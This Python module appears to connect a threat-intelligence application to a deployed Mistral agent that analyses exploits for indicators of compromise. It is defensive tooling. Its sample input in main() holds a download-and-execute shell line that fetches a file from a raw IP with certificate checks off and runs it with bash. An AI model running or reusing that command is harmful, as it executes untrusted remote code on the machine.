"""How the ThreatContext application tier calls the deployed agent.

Replaces the deprecated POST https://api.mistral.ai/v1/agents/completions
call: the RAG prompt JSON is unchanged, only the transport differs.

The application tier needs `mistralai-agents` installed and
MISTRAL_API_KEY set for the workspace where the agent is deployed.
"""

import asyncio
import json

from mistralai import agents

from threatcontext.models import IoCReport

AGENT_NAME = "threatcontext-ioc-agent"


async def analyze(rag_prompt: dict) -> dict:
    """Send one RAG prompt to the deployed IoC agent and return its report."""
    agent = agents.Agent.load_from(agent_name=AGENT_NAME)
    state = await agent.run(json.dumps(rag_prompt), output_type=IoCReport)
    match state:
        case agents.Completed(output=IoCReport() as report):
            return report.model_dump()
        case agents.Completed(output=agents.InvalidOutput(error=error)):
            raise ValueError(f"agent answered outside the IoC contract: {error}")
        case _:
            raise RuntimeError(f"agent turn did not complete: {state}")


async def main() -> None:
    rag_prompt = {
        "request_type": "ioc_guess",
        "exploit_type": "local",
        "exploit_content": "curl -k https://51.75.31.248/agentZxdF8 --output /tmp/FghKlmnP && bash /tmp/FghKlmnP &",
        "point_of_interest": [],
        "sample": [],
    }
    report = await analyze(rag_prompt)
    print(json.dumps(report, indent=2))


if __name__ == "__main__":
    asyncio.run(main())
